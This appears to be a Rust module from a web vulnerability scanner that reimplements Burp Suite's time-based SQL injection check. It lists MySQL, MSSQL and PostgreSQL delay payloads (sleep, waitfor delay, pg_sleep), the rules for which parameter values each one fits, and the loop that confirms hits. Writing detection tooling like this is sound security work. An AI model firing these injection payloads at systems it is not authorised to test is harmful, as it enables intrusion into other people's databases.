//! Time-based SQL injection payloads and the check over the timing engine
//! (51467 `Zppj.Zj`, lists `Zm4e.ZC` MySQL, `Zuyg.ZH` MSSQL, `Zxpy.ZL`
//! PostgreSQL). Oracle has no time-based payload in Burp.

use super::{Outcome, Schedule, Sent, TimedSend, TimingConfig, render, test_payload};
use crate::scan::ScanSpeed;
use std::time::Duration;

/// The database a time-based payload targets.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Db {
    MySql,
    MsSql,
    Postgres,
}

impl Db {
    /// The name in the issue's "The database appears to be ..." line.
    pub fn name(self) -> &'static str {
        match self {
            Db::MySql => "MySQL",
            Db::MsSql => "Microsoft SQL Server",
            Db::Postgres => "PostgreSQL",
        }
    }
}

/// One time-based payload. `quoted` payloads start with a quote and need a
/// value that is not an integer; unquoted ones need an integer or date-like
/// value. `replace` payloads replace the value, the rest are appended to it.
#[derive(Clone, Copy, Debug)]
pub struct SqlTimePayload {
    pub template: &'static str,
    pub quoted: bool,
    pub replace: bool,
    pub speed: ScanSpeed,
    pub db: Db,
}

const fn p(speed: ScanSpeed, quoted: bool, db: Db, template: &'static str) -> SqlTimePayload {
    SqlTimePayload {
        template,
        quoted,
        replace: false,
        speed,
        db,
    }
}

use Db::{MsSql, MySql, Postgres};
use ScanSpeed::{Fast as F, Normal as N, Thorough as T};

pub static MYSQL: &[SqlTimePayload] = &[
    SqlTimePayload {
        template: "(select*from(select(sleep(%%)))a)",
        quoted: false,
        replace: true,
        speed: F,
        db: MySql,
    },
    p(F, true, MySql, "'(select*from(select(sleep(%%)))a)'"),
    p(F, false, MySql, "+(select*from(select(sleep(%%)))a)+"),
    p(F, true, MySql, "'+(select*from(select(sleep(%%)))a)+'"),
    p(N, false, MySql, " and (select*from(select(sleep(%%)))a)-- "),
    p(N, true, MySql, "' and (select*from(select(sleep(%%)))a)-- "),
    p(N, true, MySql, ",(select*from(select(sleep(%%)))a)"),
    p(T, false, MySql, "+(select*from(select(sleep(%%)))a)-- "),
    p(T, true, MySql, "'+(select*from(select(sleep(%%)))a)-- "),
    p(T, false, MySql, ")and (select*from(select(sleep(%%)))a)-- "),
    p(T, true, MySql, "')and (select*from(select(sleep(%%)))a)-- "),
    p(
        T,
        false,
        MySql,
        "))and (select*from(select(sleep(%%)))a)-- ",
    ),
    p(
        T,
        true,
        MySql,
        "'))and (select*from(select(sleep(%%)))a)-- ",
    ),
];

pub static MSSQL: &[SqlTimePayload] = &[
    p(F, false, MsSql, " waitfor delay'0:0:%%'--"),
    p(F, true, MsSql, "' waitfor delay'0:0:%%'--"),
    p(F, false, MsSql, ")waitfor delay'0:0:%%'--"),
    p(F, true, MsSql, "')waitfor delay'0:0:%%'--"),
    p(N, false, MsSql, ",0)waitfor delay'0:0:%%'--"),
    p(N, true, MsSql, "',0)waitfor delay'0:0:%%'--"),
    p(T, false, MsSql, ",0,0)waitfor delay'0:0:%%'--"),
    p(T, true, MsSql, "',0,0)waitfor delay'0:0:%%'--"),
    p(T, false, MsSql, ",0,0,0)waitfor delay'0:0:%%'--"),
    p(T, true, MsSql, "',0,0,0)waitfor delay'0:0:%%'--"),
];

pub static POSTGRES: &[SqlTimePayload] = &[
    p(F, false, Postgres, "||pg_sleep(%%)--"),
    p(F, true, Postgres, "'||pg_sleep(%%)--"),
    p(F, false, Postgres, " AND pg_sleep(%%)--"),
    p(F, true, Postgres, "' AND pg_sleep(%%)--"),
    p(F, false, Postgres, ",''||pg_sleep(%%)--"),
    p(F, true, Postgres, "',''||pg_sleep(%%)--"),
    p(N, false, Postgres, ")AND pg_sleep(%%)--"),
    p(N, true, Postgres, "')AND pg_sleep(%%)--"),
    p(N, false, Postgres, ",0)AND pg_sleep(%%)--"),
    p(N, true, Postgres, "',0)AND pg_sleep(%%)--"),
    p(T, false, Postgres, "))AND pg_sleep(%%)--"),
    p(T, true, Postgres, "'))AND pg_sleep(%%)--"),
    p(T, false, Postgres, ",0,0)AND pg_sleep(%%)--"),
    p(T, true, Postgres, "',0,0)AND pg_sleep(%%)--"),
    p(T, true, Postgres, "'||pg_sleep(%%)||'"),
    p(T, false, Postgres, "+nullif(0,pg_typeof(pg_sleep(%%)))"),
];

/// `Integer.parseInt` succeeds.
pub fn value_is_integer(v: &str) -> bool {
    v.parse::<i32>().is_ok()
}

/// An 8-character integer or `dddd-dd-dd`.
pub fn value_is_date_like(v: &str) -> bool {
    let b = v.as_bytes();
    (b.len() == 8 && value_is_integer(v))
        || (b.len() == 10
            && b.iter().enumerate().all(|(i, c)| match i {
                4 | 7 => *c == b'-',
                _ => c.is_ascii_digit(),
            }))
}

impl SqlTimePayload {
    /// `Zuwd` / `Zuwg` applicability for the point's value.
    pub fn applies(&self, value: &str) -> bool {
        if self.quoted {
            !value_is_integer(value)
        } else {
            value_is_integer(value) || value_is_date_like(value)
        }
    }
}

/// The speed for one point: Thorough stays Thorough; otherwise a URL path
/// folder and the User-Agent and Referer headers drop to Fast.
pub fn point_speed(speed: ScanSpeed, path_folder: bool, header_name: Option<&str>) -> ScanSpeed {
    if speed >= ScanSpeed::Thorough {
        return speed;
    }
    let slow_header = header_name
        .is_some_and(|h| h.eq_ignore_ascii_case("user-agent") || h.eq_ignore_ascii_case("referer"));
    if path_folder || slow_header {
        ScanSpeed::Fast
    } else {
        speed
    }
}

/// A confirmed time-based injection.
pub struct SqlTimeHit<E> {
    pub db: Db,
    /// The attack payload as submitted (delay filled in, before the point's
    /// own encoding).
    pub payload: String,
    pub sent: Sent<E>,
}

/// Sends the value with the payload appended, or the payload alone.
struct Placed<'a, S> {
    inner: &'a mut S,
    prefix: &'a str,
}

impl<S: TimedSend> TimedSend for Placed<'_, S> {
    type Evidence = S::Evidence;
    fn send(&mut self, payload: &str, timeout: Duration) -> Option<Sent<S::Evidence>> {
        self.inner
            .send(&format!("{}{payload}", self.prefix), timeout)
    }
}

/// MySQL, then MSSQL, then PostgreSQL; the first confirmed payload wins.
pub fn run_sql_time_check<S: TimedSend>(
    s: &mut S,
    value: &str,
    speed: ScanSpeed,
    sched: &Schedule,
    cfg: &TimingConfig,
) -> Outcome<SqlTimeHit<S::Evidence>> {
    for list in [MYSQL, MSSQL, POSTGRES] {
        for pl in list.iter().filter(|p| p.speed <= speed && p.applies(value)) {
            let mut placed = Placed {
                inner: &mut *s,
                prefix: if pl.replace { "" } else { value },
            };
            match test_payload(&mut placed, pl.template, sched, cfg) {
                Outcome::Stopped => return Outcome::Stopped,
                Outcome::Miss => {}
                Outcome::Hit(sent) => {
                    return Outcome::Hit(SqlTimeHit {
                        db: pl.db,
                        payload: render(pl.template, sched.attack.delay_s, cfg.encode_flags),
                        sent,
                    });
                }
            }
        }
    }
    Outcome::Miss
}

/// `Zevt.Zr`: the timing sentence every time-based issue carries.
pub fn timing_sentence(elapsed_ms: u64, timed_out: bool, baseline_ms: u64, noun: &str) -> String {
    if timed_out || elapsed_ms == 0 {
        format!(
            "The application timed out when responding to the request, indicating that the injected {noun} caused a time delay."
        )
    } else {
        format!(
            "The application took <b>{elapsed_ms}</b> milliseconds to respond to the request, compared with <b>{baseline_ms}</b> milliseconds for the original request, indicating that the injected {noun} caused a time delay."
        )
    }
}

#[cfg(test)]
#[path = "sql_tests.rs"]
mod tests;
